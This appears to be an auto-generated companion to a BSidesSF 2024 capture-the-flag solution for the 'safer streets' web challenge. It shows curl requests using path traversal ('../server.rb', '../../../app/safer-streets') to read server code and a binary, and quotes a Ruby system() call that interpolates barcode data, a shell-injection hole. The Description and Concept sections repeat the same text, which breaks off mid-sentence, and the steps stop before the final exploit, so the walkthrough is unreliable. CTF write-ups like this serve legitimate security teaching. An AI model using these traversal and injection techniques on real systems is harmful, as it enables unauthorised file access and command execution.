# safer streets

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6C77BE00F9E88110`
> Repository: BSidesSF/ctf-2024-release
> Original path: safer-streets/solution/README.md
> Source: https://github.com/BSidesSF/ctf-2024-release/blob/cec10dbf504f0ec5d92672fb51f4dc1299cdca73/safer-streets/solution/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** CTF 2024 Release
**Difficulty:** 

## Description

First, browse the application. You should be able to create an error: Note that has a image/jpeg content-type, so it might confuse the browser. That issue grants access to two primitives: a) Read any file via path traversal b) The full path to the server For example: You can grab the safer-streets binary as well: Inspecting the Ruby code shows an shell-injection issue if you control the output of safer-streets: You can reverse or mess with the binary to discover that it's looking for an image file parameter: But it won't work on non-UPC codes. I generated a barcode using Code128, then tried to decode it: But the logic is actually faulty; here's the C code: Note that the typ check is outside the loop, which means if you have multiple barcodes they'll get concatenated (I hinted at that in one of the preview images by having two UPC codes) (it also needs to be bigger): Using that technique,

## Concept

First, browse the application. You should be able to create an error: Note that has a image/jpeg content-type, so it might confuse the browser. That issue grants access to two primitives: a) Read any file via path traversal b) The full path to the server For example: You can grab the safer-streets binary as well: Inspecting the Ruby code shows an shell-injection issue if you control the output of safer-streets: You can reverse or mess with the binary to discover that it's looking for an image file parameter: But it won't work on non-UPC codes. I generated a barcode using Code128, then tried to decode it: But the logic is actually faulty; here's the C code: Note that the typ check is outside the loop, which means if you have multiple barcodes they'll get concatenated (I hinted at that in one of the preview images by having two UPC codes) (it also needs to be bigger): Using that technique,

## Objective

Reproduce the documented solution for safer streets and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
curl 'http://localhost:8080/display?name=test'
Error in script /app/server.rb: No such file or directory @ rb_sysopen - /app/data/test
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
curl -s 'http://localhost:8080/display?name=../server.rb' | head -n20
require 'json'
require 'sinatra'
require 'pp'
require 'singlogger'
require 'open3'

::SingLogger.set_level_from_string(level: ENV['log_level'] || 'debug')
LOGGER = ::SingLogger.instance()

# Ideally, we set all these in the Dockerfile
set :bind, ENV['HOST'] || '0.0.0.0'
set :port, ENV['PORT'] || '8080'

SAFER_STREETS_PATH = ENV['SAFER_STREETS'] || '/app/safer-streets'

SCRIPT = File.expand_path(__FILE__)

LOGGER.info("Checking for required binaries...")
if File.exist?(SAFER_STREETS_PATH)
  LOGGER.info("* Found `safer-streets` binary: #{ SAFER_STREETS_PATH }")
[...]
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
curl -s 'http://localhost:8080/display?name=../../../app/safer-streets' | file -
/dev/stdin: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=fa512a55e0fbc8c4ad80483379826183f29ce161, for GNU/Linux 3.2.0, with debug_info, not stripped
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
system("/usr/bin/report-infraction --node='#{result['node']}' --img='#{photo}'")

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
$ safer-streets upc.png 
{
  "node": "52d11b6dba5e",
  "speed": "-1",
  "plate": "0123456789104"
}

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
./code128png exploit.png 'TEST CODE128'

file exploit.png
exploit.png: PNG image data, 176 x 40, 1-bit grayscale, non-interlaced

safer-streets ./exploit.png
{
  "node": "52d11b6dba5e",
  "speed": "-1",
Invalid plate type: CODE-128!
```

## Source

- Repository: `BSidesSF/ctf-2024-release`
- Path: `safer-streets/solution/README.md`
- Commit: `cec10dbf504f0ec5d92672fb51f4dc1299cdca73`
- URL: https://github.com/BSidesSF/ctf-2024-release/blob/cec10dbf504f0ec5d92672fb51f4dc1299cdca73/safer-streets/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
